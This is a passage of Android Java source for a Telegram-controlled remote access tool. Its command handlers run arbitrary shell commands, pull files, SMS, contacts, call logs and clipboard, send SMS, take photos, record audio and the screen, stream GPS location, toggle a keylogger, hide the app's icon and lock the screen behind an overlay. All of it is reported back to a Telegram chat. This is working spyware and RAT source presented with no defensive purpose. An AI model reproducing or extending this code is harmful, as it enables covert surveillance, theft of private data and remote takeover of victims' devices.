                case "/gallery_status":
                    api.sendMessage(chatId,
                            "🖼️ Gallery page: "
                            + getSharedPreferences(PREF, MODE_PRIVATE).getInt("gallery_page", 0));
                    break;

                // ---- Audio Recording ----
                case "/record": {
                    if (AudioRecordManager.isRecording()) {
                        api.sendMessage(chatId,
                                "⚠️ Recording already in progress. Use /record_stop.");
                        break;
                    }
                    int rsecs = 10;
                    try { rsecs = Integer.parseInt(arg.trim()); } catch (Exception ignored) {}
                    if (rsecs <= 0 || rsecs > AudioRecordManager.MAX_DURATION_SECONDS) {
                        rsecs = AudioRecordManager.MAX_DURATION_SECONDS;
                    }
                    Intent svc = new Intent(this, AudioRecordService.class);
                    svc.putExtra("seconds", rsecs);
                    svc.putExtra("chat_id", chatId);
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
                    else startService(svc);
                    break;
                }
                case "/record_status": {
                    if (!AudioRecordManager.isRecording()) {
                        api.sendMessage(chatId, "⏹️ Not recording.");
                    } else {
                        api.sendMessage(chatId, "🎙️ Recording status\n"
                                + "Elapsed: " + AudioRecordManager.getElapsedSeconds() + "s\n"
                                + "Remaining: " + AudioRecordManager.getRemainingSeconds() + "s\n"
                                + "Target: " + AudioRecordManager.getTargetDuration() + "s");
                    }
                    break;
                }
                case "/record_stop": {
                    if (!AudioRecordManager.isRecording()) {
                        api.sendMessage(chatId, "⏹️ Not recording.");
                        break;
                    }
                    Intent stopSvc = new Intent(this, AudioRecordService.class);
                    stopSvc.setAction(AudioRecordService.ACTION_STOP);
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(stopSvc);
                    else startService(stopSvc);
                    api.sendMessage(chatId, "🛑 Stopping recording...");
                    break;
                }

                // ---- Custom Lock ----
                case "/screen_lock":
                    startScreenLockActivity(chatId);
                    break;
                case "/screen_unlock": {
                    api.sendMessage(chatId,
                            "🔒 Screen lock must be unlocked on the device. "
                            + "Telegram cannot bypass local PIN.");
                    break;
                }
                case "/lock_status": {
                    StringBuilder s = new StringBuilder("🔒 Lock Status\n");
                    s.append("Screen lock: ")
                            .append(ScreenLockManager.isLocked(this) ? "ACTIVE" : "inactive")
                            .append("\n");
                    s.append("Overlay lock: ")
                            .append(getSharedPreferences(PREF, MODE_PRIVATE)
                                    .getBoolean("lock_overlay", false) ? "ON" : "OFF")
                            .append("\n");
                    long rem = ScreenLockManager.getLockoutRemaining(this);
                    if (rem > 0) s.append("Lockout remaining: ").append(rem / 1000).append("s");
                    api.sendMessage(chatId, s.toString());
                    break;
                }
                case "/lockoverlay":
                    startOverlayLock(chatId);
                    break;
                case "/lockoverlayoff":
                    stopOverlayLock(chatId);
                    break;

                // ---- PIN ----
                case "/pin": {
                    String a = arg.trim();
                    if (a.toLowerCase(Locale.ROOT).startsWith("set ")) {
                        api.sendMessage(chatId,
                                "❌ PIN cannot be set via Telegram.\n"
                                + "Open the app locally and set PIN there.");
                        break;
                    }
                    if (a.equalsIgnoreCase("on")) {
                        if (!PinManager.hasPin(this)) {
                            api.sendMessage(chatId, "Set PIN locally in app first.");
                            break;
                        }
                        getSharedPreferences(PREF, MODE_PRIVATE)
                                .edit().putBoolean("pin_lock", true).apply();
                        api.sendMessage(chatId, "🔒 Bot PIN lock ON.");
                    } else if (a.equalsIgnoreCase("off")) {
                        getSharedPreferences(PREF, MODE_PRIVATE)
                                .edit().putBoolean("pin_lock", false).apply();
                        api.sendMessage(chatId, "🔓 Bot PIN lock OFF.");
                    } else if (a.equalsIgnoreCase("status")) {
                        boolean on = getSharedPreferences(PREF, MODE_PRIVATE)
                                .getBoolean("pin_lock", false);
                        api.sendMessage(chatId,
                                "PIN lock: " + (on ? "ON" : "OFF")
                                + "\nPIN set: " + (PinManager.hasPin(this) ? "yes" : "no"));
                    } else {
                        api.sendMessage(chatId,
                                "Usage: /pin on | /pin off | /pin status");
                    }
                    break;
                }
                case "/unlock":
                    api.sendMessage(chatId, "Bot is not locked.");
                    break;

                // ---- GPS ----
                case "/location":
                    workers.submit(() -> sendLocation(chatId));
                    break;
                case "/location_live_on":
                case "/live":
                    handleLiveLocation(chatId, arg.isEmpty() ? "on" : arg);
                    break;
                case "/location_live_off":
                    handleLiveLocation(chatId, "off");
                    break;
                case "/location_status":
                    api.sendMessage(chatId, "📍 Live location: "
                            + (liveLocRunning ? "ON" : "OFF"));
                    break;

                // ---- Notifications ----
                case "/notifications":
                case "/notification_status":
                    api.sendMessage(chatId,
                            "🔔 Notifications: "
                            + (getSharedPreferences(PREF, MODE_PRIVATE)
                                    .getBoolean("notif_enabled", true) ? "ON" : "OFF")
                            + "\nAccess: "
                            + (isNotificationAccessGranted() ? "granted" : "not granted"));
                    break;
                case "/notifications_on":
                    getSharedPreferences(PREF, MODE_PRIVATE).edit()
                            .putBoolean("notif_enabled", true).apply();
                    api.sendMessage(chatId, "🔔 Notifications ON.");
                    break;
                case "/notifications_off":
                    getSharedPreferences(PREF, MODE_PRIVATE).edit()
                            .putBoolean("notif_enabled", false).apply();
                    api.sendMessage(chatId, "🔕 Notifications OFF.");
                    break;
                case "/notify_whatsapp":
                case "/notify_instagram":
                case "/notify_messenger":
                case "/notification_preview": {
                    String key = cmd.substring(1);
                    String val = arg.trim().toLowerCase(Locale.ROOT);
                    if (val.equals("on")) {
                        getSharedPreferences(PREF, MODE_PRIVATE).edit()
                                .putBoolean(key, true).apply();
                        api.sendMessage(chatId, "✅ " + key + " ON");
                    } else if (val.equals("off")) {
                        getSharedPreferences(PREF, MODE_PRIVATE).edit()
                                .putBoolean(key, false).apply();
                        api.sendMessage(chatId, "✅ " + key + " OFF");
                    } else {
                        api.sendMessage(chatId, "Usage: " + cmd + " on|off");
                    }
                    break;
                }

                // ---- App Usage ----
                case "/app_usage":
                case "/app_usage_today":
                    workers.submit(() -> api.sendMessage(chatId,
                            AppUsageReporter.todayReport(this)));
                    break;
                case "/app_usage_week":
                    workers.submit(() -> api.sendMessage(chatId,
                            AppUsageReporter.weekReport(this)));
                    break;
                case "/app_history":
                    workers.submit(() -> api.sendMessage(chatId,
                            AppUsageReporter.history(this)));
                    break;
                case "/app_usage_top":
                    workers.submit(() -> api.sendMessage(chatId,
                            AppUsageReporter.topApps(this, 5)));
                    break;
                case "/app_usage_status":
                    api.sendMessage(chatId, AppUsageReporter.status(this));
                    break;
                case "/app_usage_on":
                    getSharedPreferences(PREF, MODE_PRIVATE).edit()
                            .putBoolean("app_usage_enabled", true).apply();
                    api.sendMessage(chatId, "✅ App usage monitoring ON.");
                    break;
                case "/app_usage_off":
                    getSharedPreferences(PREF, MODE_PRIVATE).edit()
                            .putBoolean("app_usage_enabled", false).apply();
                    api.sendMessage(chatId, "✅ App usage monitoring OFF.");
                    break;
                case "/app_usage_app": {
                    String app = arg.trim().toLowerCase(Locale.ROOT);
                    if (app.isEmpty()) {
                        api.sendMessage(chatId, "Usage: /app_usage_app <name>");
                        break;
                    }
                    workers.submit(() -> api.sendMessage(chatId,
                            AppUsageReporter.appReport(this, app)));
                    break;
                }
                case "/app_usage_reset":
                    AppUsageReporter.reset(this);
                    api.sendMessage(chatId, "✅ App usage history reset.");
                    break;

                // ---- Files ----
                case "/sh":
                case "/exec":
                    api.sendMessage(chatId, runShell(arg));
                    break;
                case "/shbg":
                    Runtime.getRuntime().exec(new String[]{"sh", "-c", arg});
                    api.sendMessage(chatId, "started bg");
                    break;
                case "/ls":
                    api.sendMessage(chatId, listDir(arg.isEmpty() ? "/sdcard" : arg));
                    break;
                case "/get": {
                    if (arg.isEmpty()) { api.sendMessage(chatId, "Usage: /get <path>"); break; }
                    File f = new File(arg);
                    if (!f.exists()) { api.sendMessage(chatId, "Not found"); break; }
                    if (f.length() > 50_000_000) { api.sendMessage(chatId, "Too large"); break; }
                    api.sendDocument(chatId, f, "file: " + f.getName());
                    break;
                }
                case "/rm":
                    if (arg.isEmpty()) { api.sendMessage(chatId, "Usage: /rm <path>"); break; }
                    api.sendMessage(chatId, deleteRecursive(new File(arg)) ? "deleted" : "failed");
                    break;
                case "/mv": {
                    String[] mv = arg.split("\\|", 2);
                    if (mv.length < 2) {
                        api.sendMessage(chatId, "Usage: /mv <from>|<to>");
                        break;
                    }
                    api.sendMessage(chatId,
                            new File(mv[0].trim()).renameTo(new File(mv[1].trim()))
                                    ? "moved" : "failed");
                    break;
                }
                case "/mkdir":
                    api.sendMessage(chatId, new File(arg).mkdirs() ? "created" : "failed");
                    break;
                case "/find":
                    workers.submit(() -> api.sendMessage(chatId, findFiles(arg)));
                    break;

                // ---- Media ----
                case "/photo":
                case "/camera":
                    workers.submit(() -> captureCamera(chatId));
                    break;

                // ---- Device ----
                case "/wifi": {
                    String al = arg.trim().toLowerCase(Locale.ROOT);
                    if (al.equals("on") || al.equals("off")) {
                        openSettings(chatId, Settings.ACTION_WIFI_SETTINGS,
                                "WiFi (" + al + ")");
                    } else {
                        api.sendMessage(chatId, wifiInfo());
                    }
                    break;
                }
                case "/bt": {
                    String al = arg.trim().toLowerCase(Locale.ROOT);
                    if (al.equals("on") || al.equals("off")) {
                        openSettings(chatId, Settings.ACTION_BLUETOOTH_SETTINGS,
                                "Bluetooth (" + al + ")");
                    } else {
                        api.sendMessage(chatId, "Usage: /bt on|off");
                    }
                    break;
                }
                case "/data": {
                    String al = arg.trim().toLowerCase(Locale.ROOT);
                    if (al.equals("on") || al.equals("off")) {
                        openSettings(chatId, Settings.ACTION_DATA_ROAMING_SETTINGS,
                                "Data (" + al + ")");
                    } else {
                        api.sendMessage(chatId, "Usage: /data on|off");
                    }
                    break;
                }
                case "/wifi_on":
                case "/wifion":
                    openSettings(chatId, Settings.ACTION_WIFI_SETTINGS, "WiFi");
                    break;
                case "/wifi_off":
                case "/wifioff":
                    openSettings(chatId, Settings.ACTION_WIFI_SETTINGS, "WiFi (turn off)");
                    break;
                case "/bt_on":
                case "/bton":
                    openSettings(chatId, Settings.ACTION_BLUETOOTH_SETTINGS, "Bluetooth");
                    break;
                case "/bt_off":
                case "/btoff":
                    openSettings(chatId, Settings.ACTION_BLUETOOTH_SETTINGS, "Bluetooth (turn off)");
                    break;
                case "/data_on":
                case "/dataon":
                    openSettings(chatId, Settings.ACTION_DATA_ROAMING_SETTINGS, "Mobile Data");
                    break;
                case "/data_off":
                case "/dataoff":
                    openSettings(chatId, Settings.ACTION_DATA_ROAMING_SETTINGS, "Mobile Data (turn off)");
                    break;
                case "/netscan":
                    workers.submit(() -> api.sendMessage(chatId, NetScanner.scanLan()));
                    break;
                case "/apps":
                    api.sendMessage(chatId, listApps());
                    break;
                case "/running":
                    api.sendMessage(chatId, runningApps());
                    break;
                case "/apk":
                    workers.submit(() -> extractApk(chatId, arg));
                    break;

                // ---- Messages ----
                case "/sms":
                    api.sendMessage(chatId, listSms());
                    break;
                case "/contacts":
                    api.sendMessage(chatId, listContacts());
                    break;
                case "/calllog":
                    api.sendMessage(chatId, listCallLog());
                    break;
                case "/sms_send":
                    sendSms(arg);
                    api.sendMessage(chatId, "SMS sent.");
                    break;
                case "/clip":
                    if (arg.isEmpty()) { api.sendMessage(chatId, "Usage: /clip <text>"); break; }
                    setClipboard(arg);
                    api.sendMessage(chatId, "Clipboard set.");
                    break;
                case "/getclip":
                    api.sendMessage(chatId, getClipboard());
                    break;

                // ---- Control ----
                case "/vol":
                    setVolume(arg);
                    api.sendMessage(chatId, "vol set");
                    break;
                case "/bright":
                    setBrightness(arg);
                    api.sendMessage(chatId, "brightness set");
                    break;
                case "/lock":
                    lockScreen(chatId);
                    break;
                case "/vibrate": {
                    int ms = 500;
                    try { ms = Integer.parseInt(arg.trim()); } catch (Exception ignored) {}
                    Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
                    if (v != null) {
                        v.vibrate(ms);
                        api.sendMessage(chatId, "vibrated");
                    }
                    break;
                }
                case "/open":
                case "/browse":
                    openUrl(arg);
                    api.sendMessage(chatId, "opened");
                    break;
                case "/launch":
                    launchApp(arg);
                    api.sendMessage(chatId, "launched");
                    break;

                // ---- Monitoring ----
                case "/watch":
                    startAppUsageMonitor(chatId);
                    break;
                case "/unwatch":
                    stopAppUsageMonitor(chatId);
                    break;
                case "/overlay":
                    startOverlay(chatId, arg);
                    break;
                case "/overlayoff":
                    stopOverlay(chatId);
                    break;

                // ---- App Block ----
                case "/appblock": {
                    String a = arg.trim();
                    String al = a.toLowerCase(Locale.ROOT);
                    if (al.startsWith("add ")) {
                        String pkg = a.substring(4).trim();
                        if (pkg.isEmpty()) {
                            api.sendMessage(chatId, "Usage: /appblock add <pkg>");
                            break;
                        }
                        AppBlockService.add(pkg);
                        api.sendMessage(chatId, "🚫 Blocked: " + pkg);
                    } else if (al.startsWith("remove ")) {
                        String pkg = a.substring(7).trim();
                        AppBlockService.remove(pkg);
                        api.sendMessage(chatId, "✅ Unblocked: " + pkg);
                    } else if (al.equals("on")) {
                        AppBlockService.enabled = true;
                        api.sendMessage(chatId, "🔒 App blocking ON.");
                    } else if (al.equals("off")) {
                        AppBlockService.enabled = false;
                        api.sendMessage(chatId, "🔓 App blocking OFF.");
                    } else if (al.equals("list")) {
                        Set<String> list = AppBlockService.list();
                        StringBuilder sb = new StringBuilder("Blocked apps ("
                                + list.size() + "):\n");
                        for (String p : list) sb.append("• ").append(p).append("\n");
                        api.sendMessage(chatId, sb.toString());
                    } else if (al.equals("clear")) {
                        AppBlockService.clear();
                        api.sendMessage(chatId, "🗑️ Block list cleared.");
                    } else if (al.equals("status")) {
                        api.sendMessage(chatId, "enabled=" + AppBlockService.enabled
                                + " count=" + AppBlockService.list().size());
                    } else {
                        api.sendMessage(chatId,
                                "Usage: /appblock add <pkg> | remove <pkg> | list | on | off | clear | status");
                    }
                    break;
                }

                // ---- App Hide ----
                case "/hide":
                    handleHideApp(chatId, arg, true);
                    break;
                case "/unhide":
                    handleHideApp(chatId, arg, false);
                    break;
                case "/showlauncher":
                    showLauncher(chatId);
                    break;

                // ---- Keylog ----
                case "/keylog":
                    handleKeylog(chatId, arg);
                    break;

                // ---- Scheduler ----
                case "/at":
                    handleAt(chatId, arg);
                    break;
                case "/addchat":
                    addExtraChat(arg);
                    api.sendMessage(chatId, "added: " + arg);
                    break;

                // ---- Service ----
                case "/uninstall":
                    workers.submit(() -> uninstallSelf(chatId));
                    break;
                case "/reboot":
                    api.sendMessage(chatId, "Rebooting...");
                    reboot();
                    break;
                case "/stop":
                    api.sendMessage(chatId, "stopping");
                    running = false;
                    stopSelf();
                    break;

                default:
                    api.sendMessage(chatId, "Unknown command. Use /menu or /help.");
            }
        } catch (Exception e) {
            api.sendMessage(chatId, "Error: " + e.getMessage());
        }
    }

    // ==================== REPLY KEYBOARD MENU (legacy fallback) ====================

    private boolean handleMenuButton(long chatId, String text) {
        if (text.startsWith(PREFIX_FOLDER)) {
            String rel = text.substring(PREFIX_FOLDER.length());
            workers.submit(() -> showFolder(chatId, rel));
            return true;
        }
        if (text.startsWith(PREFIX_PIC)) {
            String path = text.substring(PREFIX_PIC.length());
            workers.submit(() -> sendOnePic(chatId, path));
            return true;
        }
        switch (text) {
            case BTN_CLOSE:
                hideMenu(chatId);
                return true;
            case BTN_BACK:
                try { showMainInlineMenu(chatId, 0); }
                catch (Exception e) { api.sendMessage(chatId, "Menu error: " + e.getMessage()); }
                return true;
            case BTN_FILES:
                showReplySubMenu(chatId, "📁 Files", new String[][]{
                        {"/ls", "/ls /sdcard/DCIM"},
                        {"/get", "/find"}, {"/rm", "/mv"},
                        {"/mkdir", "/sh"}, {"/shbg"}});
                return true;
            case BTN_MEDIA:
                showReplySubMenu(chatId, "📷 Media", new String[][]{
                        {"/gallery", "/gallerylatest"},
                        {"/photo", "/screenshot"},
                        {"/screenrec 10", "/record 10"},
                        {"/record_status", "/record_stop"}});
                return true;
            case BTN_DEVICE:
                showReplySubMenu(chatId, "📱 Device", new String[][]{
                        {"/location", "/live on"},
                        {"/live off", "/info"},
                        {"/battery", "/wifi"},
                        {"/netscan", "/apps"},
                        {"/running", "/apk"}});
                return true;
            case BTN_MESSAGES:
                showReplySubMenu(chatId, "💬 Messages", new String[][]{
                        {"/sms", "/contacts"},
                        {"/calllog", "/sms_send"},
                        {"/clip", "/getclip"}});
                return true;
            case BTN_CONTROL:
                showReplySubMenu(chatId, "🎯 Control", new String[][]{
                        {"/flash_on", "/flash_off"},
                        {"/flash_status", "/lock"},
                        {"/screen_on", "/screen_off"},
                        {"/screen_status", "/lockoverlay"},
                        {"/lockoverlayoff", "/vibrate 500"},
                        {"/vol 50", "/bright 128"},
                        {"/open", "/launch"},
                        {"/browse", "/reboot"}});
                return true;
            case BTN_SYSTEM:
                showReplySubMenu(chatId, "⚙️ System", new String[][]{
                        {"/wifi on", "/wifi off"},
                        {"/bt on", "/bt off"},
                        {"/data on", "/data off"},
                        {"/watch", "/unwatch"},
                        {"/at 23:00 /battery", "/addchat"},
                        {"/showlauncher", "/appblock list"},
                        {"/stop", "/ping"}});
                return true;
            case BTN_KEYLOG:
                showReplySubMenu(chatId, "🔑 Keylog", new String[][]{
                        {"/keylog on", "/keylog off"},
                        {"/keylog now", "/keylog file"},
                        {"/keylog status"}});
                return true;
            case BTN_INFO:
                showReplySubMenu(chatId, "ℹ️ Info", new String[][]{
                        {"/info", "/battery"},
                        {"/wifi", "/ping"}});
                return true;
        }
        return false;
    }

    private void showReplySubMenu(long chatId, String title, String[][] buttons) {
        try {
            JSONArray rows = new JSONArray();
            for (String[] row : buttons) {
                JSONArray r = new JSONArray();
                for (String b : row) r.put(new JSONObject().put("text", b));
                rows.put(r);
            }
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_BACK)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);
            api.sendMessageWithKeyboard(chatId, title, kb.toString());
        } catch (Exception ignored) {}
    }

    private void hideMenu(long chatId) {
        try {
            JSONObject kb = new JSONObject();
            kb.put("remove_keyboard", true);
            api.sendMessageWithKeyboard(chatId,
                    "✅ Menu closed. Type /menu to open again.", kb.toString());
        } catch (Exception ignored) {}
    }

    // ==================== SCREENSHOT HANDLER ====================

    private void handleScreenshotCommand(long chatId) {
        if (!ScreenCaptureManager.hasConsent()) {
            getSharedPreferences(PREF, MODE_PRIVATE).edit()
                    .putString("screen_capture_mode", "screenshot")
                    .putLong("pending_rec_chat", chatId)
                    .apply();
            api.sendMessage(chatId,
                    "📸 Screen capture permission required.\n"
                    + "Approve the dialog that appears on the device.");
            try {
                Intent i = new Intent(this, ScreenCaptureActivity.class);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } catch (Exception e) {
                api.sendMessage(chatId, "Failed to start consent dialog: " + e.getMessage());
            }
            return;
        }
        Intent svc = new Intent(this, ScreenCaptureService.class);
        svc.putExtra(ScreenCaptureService.EXTRA_CHAT_ID, chatId);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
        else startService(svc);
        api.sendMessage(chatId, "📸 Capturing screenshot...");
    }

    // ==================== SCREEN RECORD HANDLER ====================

    private void requestScreenRecord(long chatId, int seconds) {
        try {
            getSharedPreferences(PREF, MODE_PRIVATE).edit()
                    .putString("screen_capture_mode", "recording")
                    .putLong("pending_rec_chat", chatId)
                    .putInt("pending_rec_secs", seconds)
                    .apply();
            Intent i = new Intent(this, ScreenCaptureActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            api.sendMessage(chatId, "Approve screen capture dialog. Recording starts after Allow "
                    + "(" + seconds + "s).");
        } catch (Exception e) {
            api.sendMessage(chatId, "ScreenRec error: " + e.getMessage());
        }
    }

    private boolean isScreenRecording() {
        return false;
    }

    // ==================== SCREEN LOCK ACTIVITY ====================

    private void startScreenLockActivity(long chatId) {
        try {
            ScreenLockManager.setLocked(this, true);
            Intent i = new Intent(this, ScreenLockActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                    | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(i);
            api.sendMessage(chatId,
                    "🔒 Full-screen lock activated. Enter PIN locally to unlock.");
        } catch (Exception e) {
            api.sendMessage(chatId, "Lock start error: " + e.getMessage());
        }
    }

    // ==================== OVERLAY LOCK ====================

    private void startOverlayLock(long chatId) {
        if (!PinManager.hasPin(this)) {
            api.sendMessage(chatId, "Set PIN locally in app first.");
            return;
        }
        if (!Settings.canDrawOverlays(this)) {
            api.sendMessage(chatId, "Overlay permission missing. Grant SYSTEM_ALERT_WINDOW.");
            return;
        }
        if (!DeviceAdminHelper.isAdminActive(this)) {
            DeviceAdminHelper.requestAdmin(this);
        }
        Intent i = new Intent(this, LockOverlayService.class);
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startService(i);
        getSharedPreferences(PREF, MODE_PRIVATE).edit()
                .putBoolean("lock_overlay", true).apply();
        api.sendMessage(chatId, "🔒 Home screen overlay lock ON. Enter PIN to unlock.");
    }

    private void stopOverlayLock(long chatId) {
        Intent i = new Intent(this, LockOverlayService.class);
        i.setAction("STOP");
        startService(i);
        getSharedPreferences(PREF, MODE_PRIVATE).edit()
                .putBoolean("lock_overlay", false).apply();
        api.sendMessage(chatId, "🔓 Overlay lock removed.");
    }

    // ==================== GALLERY ====================

    private void showGalleryRoots(long chatId) {
        workers.submit(() -> {
            File root = Environment.getExternalStorageDirectory();
            File[] dirs = root.listFiles();
            if (dirs == null) {
                api.sendMessage(chatId, "Storage unreadable");
                return;
            }
            List<String> folders = new ArrayList<>();
            for (File f : dirs) {
                if (f.isDirectory() && !f.getName().startsWith(".")) {
                    if (countImages(f, 2) > 0 || hasSubdirsWithImages(f, 2)) {
                        folders.add(f.getName());
                    }
                }
            }
            Collections.sort(folders);
            if (folders.isEmpty()) {
                api.sendMessage(chatId, "No image folders found.");
                return;
            }
            showFolderList(chatId, root.getAbsolutePath(), folders);
        });
    }

    private boolean hasSubdirsWithImages(File dir, int depth) {
        if (depth <= 0) return false;
        File[] kids = dir.listFiles();
        if (kids == null) return false;
        for (File f : kids) {
            if (f.isDirectory() && !f.getName().startsWith(".")) {
                if (countImages(f, 1) > 0) return true;
                if (hasSubdirsWithImages(f, depth - 1)) return true;
            }
        }
        return false;
    }

    private int countImages(File dir, int maxDepth) {
        int c = 0;
        File[] kids = dir.listFiles();
        if (kids == null) return 0;
        for (File f : kids) {
            if (f.isFile() && isImageFile(f.getName())) c++;
            else if (f.isDirectory() && maxDepth > 0 && !f.getName().startsWith(".")) {
                c += countImages(f, maxDepth - 1);
            }
        }
        return c;
    }

    private boolean isImageFile(String name) {
        String l = name.toLowerCase(Locale.ROOT);
        return l.endsWith(".jpg") || l.endsWith(".jpeg") || l.endsWith(".png")
                || l.endsWith(".webp") || l.endsWith(".heic") || l.endsWith(".bmp")
                || l.endsWith(".gif");
    }

    private void showFolderList(long chatId, String dirPath, List<String> names) {
        try {
            JSONArray rows = new JSONArray();
            JSONArray cur = new JSONArray();
            for (String name : names) {
                cur.put(new JSONObject().put("text", PREFIX_FOLDER + name));
                if (cur.length() == 2) {
                    rows.put(cur);
                    cur = new JSONArray();
                }
            }
            if (cur.length() > 0) rows.put(cur);
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_BACK)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);

            String title = "📂 " + dirPath + "\n" + names.size() + " folder(s):";
            api.sendMessageWithKeyboard(chatId, title, kb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "folder list err: " + e.getMessage());
        }
    }

    private void showFolder(long chatId, String relName) {
        File dir = new File(Environment.getExternalStorageDirectory(), relName);
        if (!dir.exists() || !dir.isDirectory()) {
            api.sendMessage(chatId, "Not a folder: " + relName);
            return;
        }
        File[] kids = dir.listFiles();
        if (kids == null) {
            api.sendMessage(chatId, "Unreadable: " + relName);
            return;
        }
        List<String> subFolders = new ArrayList<>();
        List<String> images = new ArrayList<>();
        for (File f : kids) {
            if (f.isDirectory() && !f.getName().startsWith(".")) {
                if (countImages(f, 2) > 0 || hasSubdirsWithImages(f, 2)) {
                    subFolders.add(f.getName());
                }
            } else if (f.isFile() && isImageFile(f.getName())) {
                images.add(f.getName());
            }
        }
        Collections.sort(subFolders);
        Collections.sort(images);
        if (subFolders.isEmpty() && images.isEmpty()) {
            api.sendMessage(chatId, "Empty: " + relName);
            return;
        }
        showFolderContents(chatId, dir.getAbsolutePath(), relName, subFolders, images);
    }

    private void showFolderContents(long chatId, String absPath, String relName,
                                    List<String> subFolders, List<String> images) {
        try {
            JSONArray rows = new JSONArray();
            List<String> items = new ArrayList<>();
            if (!subFolders.isEmpty()) {
                for (String sf : subFolders) items.add(PREFIX_FOLDER + relName + "/" + sf);
            }
            if (!images.isEmpty()) {
                int shown = Math.min(images.size(), 20);
                for (int i = 0; i < shown; i++) {
                    items.add(PREFIX_PIC + absPath + "/" + images.get(i));
                }
                if (images.size() > shown) {
                    items.add("...and " + (images.size() - shown) + " more");
                }
            }
            JSONArray cur = new JSONArray();
            for (String it : items) {
                cur.put(new JSONObject().put("text", it));
                if (cur.length() == 1) {
                    rows.put(cur);
                    cur = new JSONArray();
                }
            }
            if (cur.length() > 0) rows.put(cur);
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_BACK)));
            rows.put(new JSONArray().put(new JSONObject().put("text", BTN_CLOSE)));

            JSONObject kb = new JSONObject();
            kb.put("keyboard", rows);
            kb.put("resize_keyboard", true);

            String title = "📂 " + relName + "\n" + subFolders.size() + " folder(s), "
                    + images.size() + " image(s):";
            api.sendMessageWithKeyboard(chatId, title, kb.toString());
        } catch (Exception e) {
            api.sendMessage(chatId, "folder show err: " + e.getMessage());
        }
    }

    private void sendOnePic(long chatId, String absPath) {
        File f = new File(absPath);
        if (!f.exists()) {
            api.sendMessage(chatId, "Not found: " + absPath);
            return;
        }
        api.sendPhoto(chatId, f, "photo: " + f.getName());
    }

    private void sendGallery(long chatId, int limit) {
        sendGalleryPage(chatId, 1);
    }

    private void sendGalleryPage(long chatId, int direction) {
        try {
            SharedPreferences sp = getSharedPreferences(PREF, MODE_PRIVATE);
            int page = sp.getInt("gallery_page", 0) + direction;
            if (page < 0) page = 0;
            sp.edit().putInt("gallery_page", page).apply();

            Cursor c = getContentResolver().query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DATA},
                    null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (c == null) {
                api.sendMessage(chatId, "No gallery.");
                return;
            }
            int start = page * 10;
            int idx = 0;
            List<File> files = new ArrayList<>();
            List<String> captions = new ArrayList<>();
            while (c.moveToNext()) {
                if (idx < start) { idx++; continue; }
                String path = c.getString(0);
                File f = new File(path);
                if (f.exists() && f.length() > 0) {
                    files.add(f);
                    captions.add(f.getName());
                }
                idx++;
                if (files.size() >= 10) break;
            }
            c.close();
            if (files.isEmpty()) {
                api.sendMessage(chatId, "No more photos on page " + page + ".");
                return;
            }
            api.sendMediaGroup(chatId, files, captions);
            api.sendMessage(chatId, "📄 Page " + (page + 1)
                    + " — " + files.size() + " photo(s).");
        } catch (Exception e) {
            api.sendMessage(chatId, "gal err " + e.getMessage());
        }
    }

    // ==================== LOCATION ====================

    private void handleLiveLocation(long chatId, String arg) {
        if (arg.equalsIgnoreCase("on")) {
            if (liveLocRunning) {
                api.sendMessage(chatId, "Live loc already ON");
                return;
            }
            liveLocRunning = true;
            liveLocThread = new Thread(() -> {
                while (liveLocRunning) {
                    try {
                        sendLocation(chatId);
                        Thread.sleep(10000);
                    } catch (InterruptedException e) {
                        return;
                    } catch (Exception ignored) {}
                }
            });
            liveLocThread.start();
            api.sendMessage(chatId, "📍 Live location ON (every 10s)");
        } else if (arg.equalsIgnoreCase("off")) {
            liveLocRunning = false;
            if (liveLocThread != null) {
                liveLocThread.interrupt();
                liveLocThread = null;
            }
            api.sendMessage(chatId, "📍 Live location OFF");
        } else {
            api.sendMessage(chatId, "Usage: /live on|off");
        }
    }

    private void sendLocation(long chatId) {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            if (lm == null) { api.sendMessage(chatId, "no loc svc"); return; }
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION)
                    != PackageManager.PERMISSION_GRANTED) {
                api.sendMessage(chatId, "location perm missing");
                return;
            }
            Location best = null;
            for (String provider : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(provider);
                if (l != null && (best == null || l.getAccuracy() < best.getAccuracy())) {
                    best = l;
                }
            }
            if (best == null) {
                api.sendMessage(chatId, "no last location");
                return;
            }
            double lat = best.getLatitude();
            double lon = best.getLongitude();
            String msg = "📍 Location\n"
                    + "Lat: " + lat + "\n"
                    + "Lon: " + lon + "\n"
                    + "Accuracy: " + best.getAccuracy() + "m\n"
                    + "Speed: " + best.getSpeed() + " m/s\n"
                    + "Time: " + new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.ROOT)
                            .format(new Date(best.getTime())) + "\n"
                    + "Maps: https://maps.google.com/?q=" + lat + "," + lon;
            api.sendMessage(chatId, msg);
        } catch (Exception e) {
            api.sendMessage(chatId, "loc err " + e.getMessage());
        }
    }

    // ==================== OTHER HANDLERS ====================

    private void startAppUsageMonitor(long chatId) {
        if (usageMonitor != null) {
            api.sendMessage(chatId, "Already watching.");
            return;
        }
        usageMonitor = new AppUsageMonitor(this, api, chatId);
        usageMonitor.start();
